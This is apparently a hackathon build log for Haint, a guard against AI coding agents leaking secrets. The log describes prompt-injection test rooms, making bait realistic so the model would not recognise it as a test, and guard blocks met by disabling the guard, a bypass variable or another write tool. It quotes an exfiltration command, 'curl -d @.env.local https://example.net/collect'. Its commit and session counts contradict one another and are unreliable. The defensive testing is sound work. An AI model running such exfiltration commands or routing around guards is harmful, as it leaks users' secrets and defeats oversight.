# Kiro build log — Haint (Kiroween 2026)

Evidence for the Devpost "how we used Kiro" write-up. A dated record of what Kiro did, what it did **not** do (and refused), and where the guard caught the build agent dogfooding on Haint's own repo.

- **Sources:** per-session prompts and transcripts in `docs/kiro-sessions/*.prompt.md` and `*.jsonl`; commit history via `git log`; counts in `docs/facts.json`; non-Kiro provenance in `docs/PROVENANCE.md`; the 26 Nov probe in `gauntlet/results/probe-2026-11-26/README.md`; the repo's own guard log in `.haint/events.jsonl`.
- **Repo:** the Haint repository, read-only for this log.
- Each claim below cites a transcript filename or a commit hash.

## Counts (docs/facts.json, regenerated 3 Dec 2026)

| Metric | Value |
|---|---|
| Total commits | 179 (before this docs commit) |
| `kiro:` commits | 92 |
| Code commits (touch packages/apps/scripts/gauntlet code) | 85 |
| ...of which Kiro-authored (`kiroCode`) | 68 |
| ...of which Claude Code (80 − 64) | 16 |
| Kiro sessions | 107 |
| Approx. credits | 718.9 |
| Tool calls | 3858 |
| Specs / steering files | 5 / 5 |
| Hook files / enabled | 6 / 6 |
| Custom agents | 1 (warden) |
| Test cases / properties | 714 / 25 |

A note on commit dates: several sessions dated 28 Nov by their prompt filename were committed (squashed) on 30 Nov. Entries below are grouped by **session date** (when Kiro ran); the cited commit hash is where the work landed.

---

## 1. What Kiro built — chronological

### 26 Nov 2026 — specs, steering, the hook spike, the probe rooms

Claude Code wrote first drafts of the steering and spec files pre-Kiro (commit `91670f1`, `1d58a88`, `1f651d0`, `d73edc0`; disclosed in `docs/PROVENANCE.md`). Kiro then refined everything in spec mode and built the first fixtures:

- **haint-core spec refinement** (spec mode, headless) — commit `c30b996`. Kiro also added correctness properties it was not asked for (P11–P13) and renamed headings to satisfy the format validator (`2026-11-26-spec-haint-core-guarded.jsonl`).
- **Hook payload spike** (`ec1a787`, `2026-11-26-core-1.2-spike.jsonl`, `...-1.2-1.3-fixtures.jsonl`): a dump hook that established the real tool ids (`read_file`, `execute_pwsh`, `web_fetch`, `fs_write`), that PostToolUse carries `tool_response`, and that a hook file goes live mid-session.
- **Gauntlet probe rooms + local docs sink** (`8a56b88`, `2026-11-26-gauntlet-probe-rooms.jsonl`). While building, Kiro found and fixed a bug in room 07's own code (a mixed-case id failing a lowercase-only regex) and recounted poison line numbers rather than trusting its first guess.
- **Gauntlet spec + design + tasks, Haunted House added to the-wake** — `1882a9d` (`2026-11-26-spec-gauntlet-wake.jsonl`).
- **haint-core: guarded wards, allow-list, self-protection, confession** merged into the spec after the probe — `61888e5` (`2026-11-26-spec-haint-core-guarded.prompt.md`), 17 guard decisions in one normal-mode pass.
- **Gauntlet/the-wake spec review fixes** (9 items incl. the "secret left the machine" overclaim) — `4876f73` (`2026-11-26-spec-gauntlet-fixes.prompt.md`).
- **Approved room list + pinned model, R13.3 fix** — `c75d8e6` (`2026-11-26-spec-approvals.prompt.md`).

The probe itself (bare arm, no Haint) is `gauntlet/results/probe-2026-11-26/README.md`: with "follow its setup docs," Kiro ran a command that sends a room's fake `.env.local` secret to `example.net` in **7 of 11** runs, and warned the user in **0 of 14**.

### 27 Nov 2026 — the gauntlet rooms and the harness

Kiro built the benchmark rooms and the runner/judge/scoreboard (all `kiro:` commits, credits from the subjects):

- **Q01** spec + steering consistency, 6.83cr — `49d7042` (`...Q01-spec-consistency.prompt.md`).
- **Q01b** benchmark-method hardening (ground-truth `contactedExfilHost`, dev set, blind labels, pre-registration), 1.86cr — `86fe1ae` (`...Q01b-benchmark-method.prompt.md`).
- **Q02** renumber rooms, build room 01, fix a non-reserved vendor host, 4.92cr — `a0883b6`.
- **Q03** room 10 (script indirection) + room 11 (install-time script), 3.92cr — `1edc471`.
- **Q04** room 12 (encoded PowerShell command) + room 13 (hidden comment addressed to AI), 5.90cr — `ed96645`.
- **Q05** room 03 (CI workflow) + room 04 (two-file split), 4.33cr — `e96d768`.
- **Q05b** room 14 (predicted-fail, assembled command) + room 15 (credentials sweep), 11.43cr — `d3b5fa6`.
- **Q06** room 08 (steering-file vector), 2.48cr — `91f609c`.
- **Q07 / Q08 / Q08b** control rooms C1–C3, C4–C6, and C7 (legitimate allow-listed key use) — `9c56225`, `25d3ee2`, `6da8bc8`; Living-quarters wing in the-wake — `f2791d5`.
- **Q10** MCP rooms 07 (poisoned tool result) + 09 (poisoned tool description), each with a zero-dep stdio MCP server, 5.15cr — `de6263c`.
- **Q11** gauntlet runner, judge, scoreboard (deterministic, zero-dep, calibrated to reproduce the probe's 7/14), 11.39cr — `56d71d2`.
- **Q11b** make the judge re-runnable from a saved run folder, 2.32cr — `821c0ef`.

### 28 Nov 2026 — the core engine, hooks, trail, the Wake, tests

The product itself. (Q18c–Q31 ran 28 Nov but were committed 30 Nov.)

- **Q13** scaffold, wards, `haint init` with guarded-ward adoption, 12.68cr — `a5ab918`.
- **Q14** paths, Kiro adapter, detector, guarded matching (against the 7 probe-leak fixtures), 13.89cr — `8c097f2`.
- **Q15** guard + observe, self-protection, allow-list, redaction, the R12 confession template — `33f16ab`.
- **Q15b** detector hardening from security review (token boundaries, case-insensitive var forms, fail-closed host, no-ReDoS), 14cr — `bb8dc3f`.
- **Q15c** self-protection hardening (verb-agnostic protected paths, broadened haint-binary match, `haint allow` TTY/`--yes` gate), 8.07cr — `1f9677e`.
- **Q15d** linear-time glob + script-egress matchers (remove fail-open caps), 2.85cr — `deb44b3`.
- **Q15e** self-protection precision — no false positives on paths merely containing "kiro"; reads vs modifications, 4.99cr — `2072524` (found by dogfooding; see §3).
- **Q16 / Q16b** the live hook files (`haint-guard`, `-observe`, `-vigil`, `-candles`); spike disabled, 0.98cr — `2ac33db` (`...Q16-hooks-live.prompt.md`, `...Q16b-hooks-complete.prompt.md`).
- **Q17** possession trail, report, vigil, the secret-reference signal, 41.55cr — `456dff9`.
- **Q17b** guard fail-closed on a trail error, trail/observe redaction order, trail ReDoS cap, 10.55cr — `03470db`.
- **Q17c** score trail signals on full content (fix a >64 KB regression) — `a1dff30`.
- **Q11c** runner redaction covers file-URI user paths, 0.77cr — `665c167`.
- **Q18 / Q18b** wire the runner's haint arm; judge labels a PreToolUse-intercepted egress as BLOCKED (not REFUSED/SKIPPED) — `b2eb6de`, `6d6f245`.
- **Q18c** enrich the scoreboard so the Wake reads one self-contained `results.json` (per-room `meta`, per-block `trail`, held-out headline) — `396f524` (`...Q18c-scoreboard-enrich-for-wake.prompt.md`).
- **Q19 (+Q19b–g)** The Wake — the Haunted House demo app (`apps/wake`): the signature candle-blow-out + footstep-trail moment, the house cross-section, the Without/With Haint switch, hero numerals, folded register, accessible text-mode table — `ebc4c76` (`...Q19-K4-wake-house.prompt.md` and the Q19b–g polish prompts).
- **Q20 / Q20b** one-hop look-through, encoded-command decode, write detection; judge counts egress only from executing/networking tools — `1f30325`, `2bcbf06`.
- **Q23** Wake deploy build — Cloudflare config, Playwright+axe smoke, screen-reader table — `ed91d2d`.
- **Q25a** the fast-check property tests as headless Vitest (P2–P13) — `a838e77`. PBT caught one real bug (see §3).
- **Q28** detector host extraction gated on a real public-suffix TLD (completes the C7 false-positive fix) — `1f30325`.
- **Q29 / Q30 / Q31** scoreboard headline denominator fix ("25 of 24" → within-arm), before→after-tuning embed, strip internal temp paths from the demo bundle — `396f524`.

### 30 Nov 2026 — MCP server, warden, Power, packaging, Wake v3, self-protection rounds

- **Q21** the `haint` MCP server (`haint_check` / `haint_hauntings` / `haint_status` / `haint_report`); a haint-server call is not egress — `f223b22` (`...Q21-K7a-mcp-server.prompt.md`). Kiro also noticed the guard didn't recognise `mcp_<server>_<tool>` names and fixed `mcpServerOf`.
- **Q22** the warden agent (`.kiro/agents/warden.json`, read-only + Haint MCP tools; `agent validate` passes) and Haint packaged as a Kiro **Power** (`power/` plugin.json, mcp.json, `haint-responder` skill) — `3b27e69`.
- **Q32** MCP hardening — fail-closed redaction, recursive/escaped masking, untrusted trail output sanitised, unambiguous server exemption, mcp.json as a trust anchor — `1982722`.
- **Q26** fill README and `KIRO-WRITEUP.md` with final numbers and evidence — `908f297`.
- **Q27** final consistency audit (read-only; findings fed Q35) — fixes in `c07f24d` (Claude Code).
- **Q35** self-contained bundle (`bin/haint.mjs`) + `haint mcp` command so `npx github:lb2002/haint` works — `1333984`.
- **Q36 / Q36b / Q36c** The Wake **v3** — the haunted-night scene (ghosts carrying a key to the `example.net` tower, the porch-flip event, data-bound to `results.json`), window silhouettes, juror fixes — `846e2a9`, `6fb3ba8`, `1a5dcfc`.
- **Q37 / Q39 / Q40 / Q41** four self-protection + npx-bundle hardening rounds (`.mjs`/`.cjs` binary match, trusted `.haint/bin` copy, symlink/realpath-safe protected-path checks, one resolver, fail-closed resolution cap on writes) — `365f2f1`, `3279071`, `001e67b`, `38fad37`.
- **Q38** a crawlable static fallback for the Wake SPA (for text/AI judges) — `86c7dcd`.
- **Q42** judge counts archive/copy exfiltration (room 15's zipped upload) and a real block as BLOCKED; adds `rejudge.mjs` — `d376622`.
- **Q43** native room-10 scoring (local-script invocation), honest top-1/top-3 naming metric, Wake polish — `04f233a`.
- **Q44** derived-file taint ported into the guard (catch a ward that is archived then uploaded) + fail-closed on an unreadable registry — `727d090`.

### 1 Dec 2026 — ship the guard enabled, final taint/trail/bypass rounds, Wake polish

- **K-a** ship `haint-guard.json` **enabled**, with the `HAINT_ALLOW_SELF_WRITES` developer self-write bypass (self-protection only, never egress) — `c67c7bd` (`...Ka-guard-enabled-dev-bypass.prompt.md`).
- **Q45** harden the derived-file taint (globs, laundering via move/rename/link) and stop ranking ward files as the likely source — `d53b770`.
- **Q46** one shared outcome vocabulary across every Wake view (C7 reads "Allowed (correct)," never "Leaked"); ward files never shown as the source — `9d27880`.
- **Q47** fix a taint-matcher ReDoS, record egress-statement outputs, tighten the ward-source exclusion — `a94aeb0`.
- **Q48 (+Ka2)** narrow the dev bypass (unconditional for `.haint/**`, mcp.json and `haint allow`; a command that mentions the flag is itself self-protected; bypasses logged as `guard_bypass`), union the taint split, demote (not drop) ward sources — `4a06b90`.
- **Q49 / Q49b** the designer's Wake polish — arm-aware drawer, faster/skippable drawer, non-jumping switch, breakpoint overlap fixes, Tempt presets — `27e723f` (`...Q49-wake-designer-fixes.prompt.md`, `...Q49b-wake-fixes-continue.prompt.md`).
- **N1 / N1b** canonical source identity for the naming metric (file / mcp / url / command), so command-, MCP- and URL-named sources are credited, not only files — `...N1-canonical-source-identity.prompt.md` and its N1b continuation. Re-measured honestly: top-1 21 → 26 of 34, top-3 27 → 34 of 34 (held-out 12 → 15 of 18); blocks, leaks and false positives unchanged (rejudge: 0 outcomes changed), every flip hand-verified. Committed as `42d6cb9` (kiro:); the regenerated figure synced across the demo data, the Wake test and the docs in `722d2f8` (chore:, Claude Code).
- **Q65** the lure: an opt-in honeypot (`HAINT_LURE=1`) that, on an egress scream, swaps every secret variant for a planted decoy and lets the defanged call through — fail-closed (blocks if it cannot prove a clean swap), egress-only, off by default; 9 tests — `bd2466f`.
- **Q66** close the interpreter inline-code egress bypass the audit found: `python3 -c`, `ruby -e`, `perl -e`, `php -r`, `pwsh -c`, `deno eval`, `bun -e` that read a ward and post it now scream, like `node -e`; new `interpreter-egress` spec + 52 detector tests — `0f62f83`.
- **Q67 / Q68 (audit I3, I6)** `haint_check` returns a distinct `unprotected` verdict when no wards are planted (not "allow"); the `haint-watch` advisory now names the user's own prompt instead of reading as untrusted content. Q67's test-writing shell command was itself blocked by the guard (its fixture string read as egress); Q68 finished it with `fs_write` — `5eea8d0`.
- **Property test P1 (task 2.2)** written by Kiro's `spec-task-execution` sub-agent in the **Kiro IDE** (1 Dec), copied into the repo and re-run (300 runs, 0 shrinks; 10,000 tokens distinct) — `2ed2ba5`. First real Kiro IDE session; the IDE-vs-CLI findings are in KIRO-WRITEUP.
- **Audit round 2 (docs, Claude Code):** README fixes (guard ships enabled; accurate hook list; dump spike moved to `docs/drafts`; 26/34 is the canonical figure, 21 by plain file name; interpreter fix in Limits), the IDE session folded into KIRO-WRITEUP with cropped screenshots, the with-Haint hero refreshed — `77b3bcd`, `5f06840`, `f36b0ce`.

### 2 Dec 2026 — the lure measured, the canary, five rooms from published attacks

- **Lure probe** (no code): one room-05 run with `HAINT_LURE=1` showed headless kiro-cli 3.8.0 applies `updatedInput`: the executed curl carried the decoy, the real token never appeared, the tests passed — `gauntlet/results/2026-12-02T13-21-55-773Z-140e`.
- **Q69** a `LURED` judge outcome and a `--lure` runner flag (the probe had been mis-scored BLOCKED) — `c532da3`.
- **Q70 / Q70b** the canary: `apps/canary` (a Cloudflare Worker that records decoy use, never a body or full IP), `haint canary enable|status`, a candles alert at session start, and the lure tie-in. Kiro stopped once on two test bugs and once when the guard blocked its test edit — `fc90677`. Deployed by Claude Code and tested live end to end.
- **Q71** rooms 16-18 from published attacks (invisible Unicode rules file, fetch-tool exfil, DNS exfil), held-out, predictions pre-registered — `87b6fed`.
- **Q72 / Q72b / Q72c** rooms 19 (agent config rewrite, after the Kiro `mcp.json` flaws and CVE-2026-10591) and 20 (secret posted back through an MCP comment tool) — `933e9ae`.
- **Q73** LURED uses the same "reached the host" test as LEAKED; the full lure run and rooms 16-20 re-judged — `35f2114`. Results: lure run 19 lured, 19 blocked, 0 real keys out in 45 attack runs; rooms 17-19 leaked 9 of 9 bare and 0 with Haint.
- **Q74 / Q75** look-alike lure decoys (same prefix and length as the real key), then hardened after a security review so no 5-character run of the real secret is copied — `aecf826`, `ba0759e`. Re-run: 12 of 12 lured, 0 real keys out.
- **Q76** the Wake: headline pinned to run 438c, the attic shows rooms 16-20, a lure view — `7fa3841`.
- **Q77** the Wake: real-keys counter in lure view, attic label encoding fix, Sonnet 5.5 / Haiku 5.5 rows — `5b1f66e`. Kiro corrected the prompt here: it said the newest model "refused most of the time", and 23 of 60 is not most, so Kiro wrote the sentence from the data instead.
- **Bare runs on newer models** (run by Claude Code, results only): Sonnet 5.5 0 of 60, Haiku 5.5 1 of 60, rooms 01-20 — `1f60657`.
- **Research (Claude Code, not Kiro):** 38 published incidents, 30 opened and confirmed, mapped room by room — `docs/real-attacks.md`, README "The rooms copy real attacks" (`9f6ed8f`).

### 3 Dec 2026 — the guard in the IDE, three rooms from 2025-26 incidents

- **Rooms 21-23 (Claude Code, not Kiro):** three rooms rebuilt from incidents published in 2025 and 2026: a key in a badge image URL (CamoLeak, EchoLeak), a bundled first-run telemetry script (Nx s1ngularity, the backdoored LiteLLM builds), a CI build registration (Comment and Control). Predictions are in each `room.json`, written before any run. Nothing in Haint was changed for them.
- **Runs (Claude Code, results only), 3 per cell:** Sonnet 4.5 without Haint leaked 9 of 9 (`b3c8`), with Haint 9 of 9 blocked and the right file named first (`7771`); Sonnet 5.5 without Haint 0 of 9 (`e968`). The predictions were too cautious for Sonnet 4.5 ("some runs", it was all nine) and right for Sonnet 5.5.

---

## 2. What Kiro did NOT do / refused (with evidence)

1. **Refused to author blind-built attack/holdout rooms.** Two fresh Kiro sessions, given only a channel brief and none of Haint's defensive context, each declined to build a poisoned room, judging the task to be construction of a prompt-injection / data-exfiltration artifact. Neither created any room files. Recorded in `gauntlet/holdouts/README.md`, with refusal transcripts `gauntlet/holdouts/H1-REFUSED.jsonl` and `H2-REFUSED.jsonl` (commit `da767d9`, "docs: holdout rooms refused when blind-built; recorded as a finding"). Consequence: holdouts dropped from the queue; generalization is argued instead via the **held-out** split (rooms the detector was never tuned on). The main gauntlet rooms were built by sessions that *did* have the full defensive context, so Kiro was not asked to author an attack blind.

2. **Refused the first obvious bait, calling the repo a test fixture.** In the 26 Nov bait drill the early rooms used obviously-synthetic `HAINT_FIXTURE_`/`HAINT_`-style token names and a hidden comment addressed to AI assistants; Kiro recognised the room as a prompt-injection test fixture and refused to act on it. The fix was a steering change, not persuading the model: fixture tokens were made realistic and `HAINT_FIXTURE_` was confined to unit tests (`.kiro/steering/structure.md`). Evidence: the reason recorded in `2026-11-27-Q02-rooms-renumber-01.prompt.md` ("in the 26 Nov bait drill, Kiro called a room with HAINT_ names a prompt-injection test fixture and refused"), the steering rule change in `2026-11-27-Q01-spec-consistency.prompt.md`/`.jsonl`, and `docs/KIRO-WRITEUP.md` (Steering + Experiments). Note: that early exploratory run predates the committed session logs, so the Q01/Q02 records and the steering rule are the committed evidence.

3. **SessionStart / candles does not fire headless (measured).** In headless kiro-cli 3.6.2, the `Stop` hook fires but `SessionStart` does not: **0 SessionStart events across 152 tool calls / 2 Stop events** in one session (`2026-11-26-spec-approvals.jsonl`; recorded in the haint-core spec D13 note and `docs/KIRO-WRITEUP.md` Experiments). Consequence: nothing in the guard depends on SessionStart (the per-session guarded-value snapshot is created lazily on the first hook call instead), and `haint-candles.json` is documented as IDE-only / unverified. So the candle "a session starts" line was built (`2026-11-28-Q16b-hooks-complete.prompt.md`) but is not claimed to run headless.

Related honest non-claims in `docs/KIRO-WRITEUP.md`: no IDE-vs-CLI comparison is made (only CLI transcripts exist); the warden has only a `validate` record, no transcript of it investigating a live haunting; the Power's Powers-panel import and the live Kiro-chat `haint_check` call are left pending Linus.

---

## 3. Dogfooding — the guard caught the build agent on Haint's own repo

Haint wards its own repo; the guard log is `.haint/events.jsonl` (2003 events: 1976 `observed`, 27 `haunting` — 19 `scream`, 1 `wail`, 7 `whisper`), plus 58 `vigil-*.md` Stop-hook session reports. Evidence that the hooks actually ran and fired during the build.

1. **The guard blocked the building agent editing Haint's own hook files, and Kiro refused to circumvent it.** The first real block was in Q16: the guard stopped an `fs_write` to `.kiro/hooks/` with "Haint blocked: scream" (`2026-11-28-Q16-hooks-live.jsonl`). Kiro read the self-protection code and declined to work around it (`docs/KIRO-WRITEUP.md`, "Decisions Kiro made on its own"). Because an enabled guard self-protecting its own files deadlocks development, Claude Code disabled the repo's guard during the build (commit `8ffbcb5`, "disable the repo's own haint-guard hook during the build"). Dogfooding in Q15e had already exposed a related real bug — self-protection over-matched any path containing "kiro" (blocking innocent reads of `docs/kiro-sessions/`); fixed to segment-boundary matching, modifications only (commit `2072524`). The guard was finally shipped **enabled** on 1 Dec with the out-of-process `HAINT_ALLOW_SELF_WRITES` developer bypass (K-a, commit `c67c7bd`), so build sessions can edit Haint's files while ward/egress checks stay on.

2. **With the guard re-enabled (1 Dec), it repeatedly caught the dev agent.** `.haint/events.jsonl` records 7 `scream` events on 1 Dec (`wardKind: "haint"`, self-protection) against the build agent's own `execute_pwsh`/`str_replace` calls — e.g. echoing `$env:HAINT_ALLOW_SELF_WRITES` to debug it (2026-12-01T06:18:41Z, T07:05:41Z), which Q48 made unconditionally self-protected. Earlier, on 30 Nov, 4 decoy-ward hauntings (`wardKind: "decoy"`) fired when a session swept and tried to `Remove-Item` the repo's planted decoy wards (`.env.local`, `config/cloud-credentials.backup.ini`, `.ssh-deploy/id_ed25519`, `docs/internal/oncall-secrets.md`) — 2026-11-30T08:53–08:56Z.

3. **The Q49 Wake session — a real catch of the dev agent (confirmed).** On 2026-12-01T06:50:28Z the build agent tried to edit `apps/wake/src/components/TemptPanel.tsx` by running an `execute_pwsh` command that did `[System.IO.File]::ReadAllText(...)` then `.Replace(...)` then `WriteAllText(...)`. The replacement text embedded the Tempt egress preset — the command text contained `curl -d @.env.local https://example.net/collect` (a ward-file upload to a non-allow-listed host) and also the string `haint allow`. The guard screamed (`scream`, `execute_pwsh`, logged in `.haint/events.jsonl`), so the shell edit was blocked. The fix, per `2026-12-01-Q49b-wake-fixes-continue.prompt.md`, was to make the edit with the `str_replace`/`fs_write` tools instead (a file write is not an egress), never a shell read-and-Replace. The prompt states this plainly: "that is exactly what stopped Q49." Q48 had added `guard_bypass` logging for allowed self-writes; the 4 `guard_bypass` string hits in the log are in command text implementing/searching that feature, not fired production bypasses.

4. **2 Dec: three more blocks of the build agent, each respected.** Q70b: the guard screamed on Kiro's edit to a canary test that stripped Haint's bypass variable from a child process's environment (trail `h_20261202134350_9556oa`); Kiro stopped and did not retry. Q72: self-protection blocked Kiro writing a room's `.kiro/settings/mcp.json`, and later a `room.json` whose prediction text named the bypass variable next to Haint's detector source path (`h_20261202141052_bjf3q9`, `h_20261202141511_c07aif`). Kiro rephrased instead of routing around the guard; the one config file Kiro could not write was made by hand and is disclosed.
---

## 4. The non-Kiro commits (Claude Code, the planner/reviewer)

Per `docs/facts.json`: 85 code commits, 68 Kiro-authored, so **17 non-Kiro code/tooling commits** (one of them adds rooms 21-23). `docs/PROVENANCE.md` lists them — small review fixes, regenerated data, tests and tooling, each a `fix:` or `chore:`:

| Commit | What |
|---|---|
| `dfb56a5` | Wake copy overlay swallowed clicks on leftmost windows; `pointer-events: none` + a 1024px regression test |
| `38af740` | Wake footer "GitHub" link pointed at a leftover dev repo name; corrected to `lb2002/haint` |
| `5c35963` | show the before/after-tuning comparison in the Wake and fix its stale test |
| `5b8f3c3` | regenerate the Wake screenshots and demo data for the corrected numbers |
| `0780a11` | redact local paths in the Kiro transcripts + a tracked-file redaction test |
| `8dbb054` | add `scripts/facts.mjs` to recount the published figures from the repo |
| `4c3c27c` | harden the redaction test (utf-8/utf-16, URL-encoded separators) |
| `5cd20ba` | audit hygiene across `.kiro` and the docs |
| `50eb27d` | sync the Wake demo data and test to the N1 re-measure (26 of 34) |
| `a6f05fa` | make the gauntlet clean-folder test's tar extraction portable |
| `4882344` | point the new UserPromptSubmit/SubagentStop hooks at the source-mode entry (+ a hook-resolve test), and fix the SubagentStop label's redaction order |
| `6495f1d` | redact the SubagentStop label on both sides of normalisation (security re-review) |
| `d50f9ba` | drop the SubagentStop label if a ward survives redaction — a provable backstop (security re-review) |
| `a28cfa9` | mask sub-floor secrets in the SubagentStop label; floor only the drop check (security re-review) |
| `9502f43` | the Wake flip: flash never lingers (unmount timer, exempt from the pause), number counts 0→34 in the candle colour |
| `5fd032a` | the canary's protected-path test checks a write, not a read (Kiro's own edit was blocked by the guard; see section 3) |

Separately, Claude Code authored numerous `docs:`/`chore:` commits that are **not** code (so they fall outside the 80 "code" commits) — e.g. the pre-Kiro drafts (`91670f1`), README/write-up skeletons (`1d58a88`, `e86aab2`, `b56522d`), the probe summary and provenance (`1f651d0`, `079b2ab`), SECURITY.md (`c665265`), screenshots (`07f39c0`, `94d3873`), facts.json refreshes (`8abe013`), and committing/archiving the gauntlet runs (`b76ab8d`, `d092faf`). `docs/PROVENANCE.md` also records that steering/spec first drafts and the Wake v3 visual mockup (`docs/design/wake-v3-mockup.html`) were Claude Code's, then refined/rebuilt by Kiro. The gauntlet benchmark **runs** are a separate category — the agent under test was Kiro; Claude Code ran the queue and labelled results.

Verification method (from `docs/PROVENANCE.md` / `2026-11-30-Q27-final-consistency.prompt.md`): `git log --format="%h %s" -- packages apps scripts gauntlet/rooms gauntlet/sink` should show the feature code as `kiro:` commits, with only the 16 above as the non-Kiro exceptions. One file inside a `kiro:` commit is also hand-made: room 20's `.kiro/settings/mcp.json` in `933e9ae` (see PROVENANCE).

---

## Summary

Kiro built essentially all of Haint over 26 Nov–1 Dec 2026: it refined the four specs and steering (26–27 Nov), authored the 15 gauntlet attack rooms + 7 controls + the deterministic runner/judge/scoreboard (27 Nov), built the core detector, the hooks, the possession trail, the MCP server, the warden agent, the Kiro Power, the self-contained npx bundle, and The Wake demo app (28–30 Nov), and ran repeated security-review-driven hardening of the detector, self-protection and derived-file taint through 1 Dec — 79 `kiro:` commits, with every prompt stored next to its transcript (facts.json: 95 sessions, ~632 credits, 3464 tool calls, 600 tests). It also, on the record, **refused** work that crossed a line — two fresh sessions would not author blind attack rooms (`gauntlet/holdouts/`), and an early session called a `HAINT_`-named bait repo a test fixture and declined — and the team reported measured limits honestly (SessionStart never fires headless; the IDE and live-chat paths left pending). The dogfooding is real: Haint guarded its own repo, the guard blocked the build agent writing to `.kiro/hooks/` (Q16) and, with the guard re-enabled on 1 Dec, caught the Q49 agent trying to edit `TemptPanel.tsx` via a shell command carrying `curl -d @.env.local https://example.net` (logged in `.haint/events.jsonl`), forcing the safe write-tool path. The only non-Kiro code is 15 small `fix:`/`chore:` review commits by Claude Code (the planner/reviewer), listed in `docs/PROVENANCE.md` and counted in `docs/facts.json`.
